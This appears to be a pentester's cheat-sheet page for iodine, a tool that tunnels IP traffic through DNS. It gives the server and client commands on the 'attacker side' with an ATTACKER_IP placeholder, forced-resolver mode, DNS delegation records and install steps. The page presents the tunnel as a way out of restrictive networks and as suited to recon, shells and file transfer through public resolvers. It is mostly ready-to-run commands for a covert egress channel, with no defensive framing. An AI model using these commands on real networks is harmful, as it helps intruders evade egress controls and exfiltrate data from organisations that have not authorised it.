# Introduction

+ iodine creates an IP-over-DNS tunnel — it gives both ends a real `tun` interface, so you get true IP connectivity through a DNS-only egress path.
+ Faster and more protocol-clean than dnscat2 for IP forwarding (dnscat2 is the C2-ish sibling); iodine is the classic IP-over-DNS workhorse.
+ Data rides inside DNS queries/answers for subdomains of your domain, using several encodings (raw/TXT/NULL/TXT-typed) auto-negotiated with the resolver.
+ Server is `iodined` (on your box), client is `iodine` (behind the restrictive network).

# Commands

1. **Start the server (attacker side, tunnel subnet 10.0.0.0/24):**
```bash
$ sudo iodined -f -P secretpass 10.0.0.1 tun.example.com
```
+ `-f` stays in the foreground; creates the tun interface with IP 10.0.0.1 and waits for clients.

2. **Start the client (behind the restrictive network):**
```bash
$ sudo iodine -f -P secretpass ATTACKER_IP tun.example.com
```
+ Tries a direct/raw connection first, then falls back to plain DNS; on success you get an `iodine0` interface on both ends.

3. **Force DNS-only mode via intermediate resolvers:**
```bash
$ sudo iodine -f -P secretpass -r tunnel.example.com
```
+ `-r` skips the direct-connect attempt and goes through normal resolvers (use when raw mode fails).

4. **Test IP connectivity and explore the remote network:**
```bash
$ ping -c 3 10.0.0.1
$ ssh user@10.0.0.1
```
+ Traffic just uses the `tun` interface — no per-tool proxy config needed; the `iodine-client-start` helper script also automates client startup on Debian/Kali.

## Options

+ `-f` — run in the foreground (debugging); `-P pass` — shared tunnel password (both ends must match).
+ `10.0.0.1` (server) — tunnel endpoint IP; the subnet mask defaults to /24.
+ `-r` — force intermediate-resolver (pure DNS) mode on the client.
+ `-m fragsize` — tune fragment size; `-t` connection timeout; `-D` debug level.

## Notes

+ Delegate DNS: create an NS record pointing `tunnel.example.com` at your server (e.g., `tunnel IN NS tunnelsrv.example.com.` + `tunnelsrv IN A YOUR_IP`), and make sure UDP/TCP 53 reaches you.
+ Kali: `apt install iodine`; Arch: `pacman -S iodine` (or `yay -S iodine-git` for the latest build).
+ Traffic is protected by CRC32 + password-derived encoding, but it is NOT strong crypto — run SSH/VPN inside the tunnel for real confidentiality.
+ Throughput is modest (~100-500 Kbps best case) — fine for recon/shells/light file transfer, not for RDP.
+ If the network's resolvers cache or filter responses aggressively, `-r` mode with common resolvers (8.8.8.8/1.1.1.1) usually still gets through.
